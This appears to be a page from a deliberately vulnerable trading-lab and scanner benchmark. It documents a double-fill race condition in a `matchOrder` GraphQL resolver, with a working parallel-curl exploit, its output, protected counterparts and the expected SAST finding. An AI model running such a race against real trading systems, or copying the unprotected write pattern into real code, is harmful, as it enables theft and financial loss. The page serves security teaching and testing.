<a id="logic-005"></a>
# LOGIC-005 — `matchOrder`: an order filled twice

*Part of [`LOGIC` — business-logic flaws](README.md).*

<a id="logic-005-agent"></a>
## LOGIC-005 — agent reference

- **Source:** `apps/trading/src/orders/match-order.resolver.ts`
- **Operation:** GraphQL `matchOrder(orderId: ID!)`, an administrator.
- **Sink:** `if (order.side === OrderSide.BUY) { await this.wallets.adjust(...); …`: the credit and the fill are two writes in no transaction.
- **Flow:** `findOneBy` (status `OPEN` seen) → `adjust` (credit) → `update` (status `FILLED`): two writes in no transaction, so two callers both see the order `OPEN`.
- **Counterparts:** `apps/trading/src/markets/tick-prices.resolver.ts` (`tickPrices`: one transaction, row locks on the crossed orders, a conditional update on the status), `apps/trading/src/orders/settle-order.resolver.ts` (`settleOrder`: a unique key on (`orderId`, `tickId`) refuses the repeat).
- **Tests:** `apps/trading/test/scenarios/logic.int-spec.ts`.
- **Expected finding:** CWE-362, SAST, on `apps/trading/src/orders/match-order.resolver.ts`. A SAST tool must report a state read, then acted on, in no transaction. A report on the protected counterparts for this CWE is a false positive.

<a id="logic-005-student"></a>
## LOGIC-005 — student guide

Matching an order against the market credits the buyer's wallet and then marks the order filled. The two are separate writes, and nothing holds the order between them: two callers that read the order while it is still `OPEN` both credit the wallet, and both then mark it `FILLED`. The buyer is paid twice for one order.

The line (`apps/trading/src/orders/match-order.resolver.ts`):

```ts
// LOGIC-005 / CWE-362: the credit and the fill are two writes in no transaction; two callers both see the order OPEN
if (order.side === OrderSide.BUY) {
  await this.wallets.adjust(...);
```

<a id="logic-005-exploit"></a>
## LOGIC-005 — exploit lab

Run on 2026-11-28 against the whole lab on the port set 4600, 4601 to 4603, 4611, 4612, after a reset. `$AD` is the administrator's token. `log005.json` holds the variables `{"orderId": "1"}`. Two parallel calls on order 1, Alice's resting buy of 0.5 BTC:

```console
$ curl -s $URL/graphql -H 'content-type: application/json' -H "authorization: Bearer $AD" -d @log005.json &
$ curl -s $URL/graphql -H 'content-type: application/json' -H "authorization: Bearer $AD" -d @log005.json &
{"data":{"matchOrder":{"id":"1","status":"FILLED"}}}
{"data":{"matchOrder":{"id":"1","status":"FILLED"}}}
```

Both callers saw the order `OPEN`. Alice's bitcoin wallet afterwards:

```console
$ curl -s $URL/graphql -H 'content-type: application/json' -H "authorization: Bearer $A" \
    -d '{"query":"{ wallet { asset balance } }"}' | jq -c '.data.wallet[] | select(.asset == "BTC")'
{"asset":"BTC","balance":"1.00000000"}
```

Twice 0.5 was credited, 1.00000000 BTC in all. And the trades order 1 holds, the seed's two included:

```console
$ curl -s $URL/graphql -H 'content-type: application/json' \
    -d '{"query":"query($symbol: String!) { trades(symbol: $symbol, limit: 200) { orderId } }","variables":{"symbol":"BTC-USD"}}' \
    | jq -c '[.data.trades[] | select(.orderId == "1")] | length'
4
```

Two trades were written for one order.

**Counterpart 1 — `tickPrices`, twice in parallel.** One transaction, row locks on the crossed orders, a conditional update on the status. The first step is minus two percent, which crosses Alice's buy at 64000.00:

```console
$ curl -s $URL/graphql -H 'content-type: application/json' -H "authorization: Bearer $AD" -d '{"query":"mutation { tickPrices { symbol referencePrice } }"}' &
$ curl -s $URL/graphql -H 'content-type: application/json' -H "authorization: Bearer $AD" -d '{"query":"mutation { tickPrices { symbol referencePrice } }"}' &
{"data":{"tickPrices":[{"symbol":"BTC-USD","referencePrice":"63700.00"},{"symbol":"DOGE-USD","referencePrice":"0.12"},{"symbol":"ETH-USD","referencePrice":"3136.00"},{"symbol":"SOL-USD","referencePrice":"147.00"},{"symbol":"XRP-USD","referencePrice":"0.49"}]}}
{"data":{"tickPrices":[{"symbol":"BTC-USD","referencePrice":"63700.00"},{"symbol":"DOGE-USD","referencePrice":"0.12"},{"symbol":"ETH-USD","referencePrice":"3136.00"},{"symbol":"SOL-USD","referencePrice":"147.00"},{"symbol":"XRP-USD","referencePrice":"0.49"}]}}
```

Filled once, credited once, one trade:

```console
$ curl -s $URL/graphql -H 'content-type: application/json' -H "authorization: Bearer $AD" \
    -d '{"query":"query($id: ID!) { orderDetails(id: $id) { id status } }","variables":{"id":"1"}}'
{"data":{"orderDetails":{"id":"1","status":"FILLED"}}}
$ curl -s $URL/graphql -H 'content-type: application/json' -H "authorization: Bearer $A" \
    -d '{"query":"{ wallet { asset balance } }"}' | jq -c '.data.wallet[] | select(.asset == "BTC")'
{"asset":"BTC","balance":"0.50000000"}
$ curl -s $URL/graphql -H 'content-type: application/json' \
    -d '{"query":"query($symbol: String!) { trades(symbol: $symbol, limit: 200) { orderId } }","variables":{"symbol":"BTC-USD"}}' \
    | jq -c '[.data.trades[] | select(.orderId == "1")] | length'
3
```

**Counterpart 2 — `settleOrder(orderId, tickId)`, the same tick twice.** The unique key on (`orderId`, `tickId`) refuses the repeat. `log005c2.json` holds the variables `{"orderId": "1", "tickId": "tick-scenario-5"}`:

```console
$ curl -s $URL/graphql -H 'content-type: application/json' -H "authorization: Bearer $AD" -d @log005c2.json
{"data":{"settleOrder":{"id":"1","status":"FILLED"}}}
$ curl -s $URL/graphql -H 'content-type: application/json' -H "authorization: Bearer $AD" -d @log005c2.json
{"data":{"settleOrder":{"id":"1","status":"FILLED"}}}
```

Both calls answer `FILLED`, and nothing is credited twice: the same two readings answer `{"asset":"BTC","balance":"0.50000000"}` and `3`.

<a id="logic-005-safe"></a>
## LOGIC-005 — vulnerable and protected

| | Operation | What it does with the same two calls |
| --- | --- | --- |
| Vulnerable | `matchOrder(orderId)` | Two callers both read the order `OPEN` and both credit the wallet: 1.00000000 BTC for an order of 0.5, and two trades |
| Counterpart 1 | `tickPrices` | One transaction with row locks on the crossed orders and a conditional update on the status: the second caller waits, then sees the order `FILLED` and changes nothing |
| Counterpart 2 | `settleOrder(orderId, tickId)` | A unique key on (`orderId`, `tickId`): the second settlement of one tick answers the order as it is and writes no second trade, so no second credit |

**Scoped claim.** Each counterpart defeats this flaw for identical input: the second call that credits Alice's wallet a second time through `matchOrder` credits nothing through either counterpart, whichever of the two arrives second. The claim is not that a transaction or a unique key settles every race in the service; only that this order is filled and credited once through them.

<a id="logic-005-tests"></a>
## LOGIC-005 — tests

`apps/trading/test/scenarios/logic.int-spec.ts`, describe `LOGIC-005 — matchOrder fills an order twice`. The races fire their requests with `Promise.all` and assert the end state, each read against the seed's baseline (order 1 already has two seeded trades):

- **The exploit:** two parallel matchOrder calls credit half a bitcoin twice: two calls answered, 1.00000000 BTC in Alice's wallet, two trades more for order 1.
- **Counterpart 1:** the tickPrices counterpart, twice in parallel: filled once, one trade.
- **Counterpart 2:** the settleOrder counterpart, the same tick twice: one trade, the unique key.

The collection `postman/trading/vuln-nestjs.trading.postman_collection.json` carries the request `LOGIC-005 matchOrder fills an open order`.
